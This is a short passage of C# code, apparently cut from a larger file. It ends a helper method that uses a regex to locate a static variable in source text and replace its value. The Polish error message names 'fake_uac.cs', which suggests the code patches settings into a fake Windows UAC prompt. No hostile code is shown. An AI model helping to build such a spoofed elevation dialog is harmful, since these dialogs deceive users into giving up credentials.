        string pattern = @"^([ \t]*)static\s+\S+\s+" + Regex.Escape(varName) + @"\s*=[^\r\n;]*;";
        Match m = Regex.Match(code, pattern, RegexOptions.Multiline);
        if (!m.Success)
            throw new Exception("Nie znaleziono w kodzie zmiennej '" + varName + "'.\nMoże fake_uac.cs został zmieniony?");

        Match orig = Regex.Match(m.Value, @"(static\s+\S+\s+" + Regex.Escape(varName) + @")\s*=");
        string prefix = m.Groups[1].Value + orig.Groups[1].Value;
        string replacement = prefix + " = " + newValueExpr + ";";

        return code.Substring(0, m.Index) + replacement + code.Substring(m.Index + m.Length);
    }
}
